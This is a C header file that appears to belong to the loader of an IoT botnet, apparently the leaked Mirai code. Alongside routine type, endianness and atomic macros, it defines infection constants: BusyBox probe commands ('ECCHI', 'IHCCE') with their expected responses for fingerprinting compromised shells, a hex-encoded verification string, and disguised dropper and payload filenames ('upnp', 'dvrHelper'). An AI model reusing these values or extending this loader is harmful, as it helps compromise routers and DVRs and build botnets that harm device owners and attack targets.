#pragma once

#include <stdint.h>
#include "config.h"

#define STDIN   0
#define STDOUT  1
#define STDERR  2

#ifndef FALSE
#define FALSE   0
#endif
#ifndef TRUE
#define TRUE    1
#endif
typedef char BOOL;

typedef uint32_t ipv4_t;
typedef uint16_t port_t;

#if defined(__BYTE_ORDER__) && defined(__ORDER_BIG_ENDIAN__)
#if __BYTE_ORDER__ == __ORDER_BIG_ENDIAN__
#define LOADER_BIG_ENDIAN
#else
#define LOADER_LITTLE_ENDIAN
#endif
#elif defined(BYTE_ORDER) && defined(BIG_ENDIAN) && defined(LITTLE_ENDIAN)
#if BYTE_ORDER == BIG_ENDIAN
#define LOADER_BIG_ENDIAN
#else
#define LOADER_LITTLE_ENDIAN
#endif
#else
#define LOADER_LITTLE_ENDIAN
#endif

#define ATOMIC_ADD(ptr, i) __sync_fetch_and_add((ptr), (i))
#define ATOMIC_SUB(ptr, i) __sync_fetch_and_sub((ptr), (i))
#define ATOMIC_INC(ptr) ATOMIC_ADD((ptr), 1)
#define ATOMIC_DEC(ptr) ATOMIC_SUB((ptr), 1)
#define ATOMIC_GET(ptr) ATOMIC_ADD((ptr), 0)

#define VERIFY_STRING_HEX   "\\x6b\\x61\\x6d\\x69"
#define VERIFY_STRING_CHECK "kami"

#define TOKEN_QUERY     "/bin/busybox ECCHI"
#define TOKEN_RESPONSE  "ECCHI: applet not found"

#define EXEC_QUERY     "/bin/busybox IHCCE"
#define EXEC_RESPONSE  "IHCCE: applet not found"

#define FN_DROPPER  "upnp"
#define FN_BINARY   "dvrHelper"

extern char *id_tag;
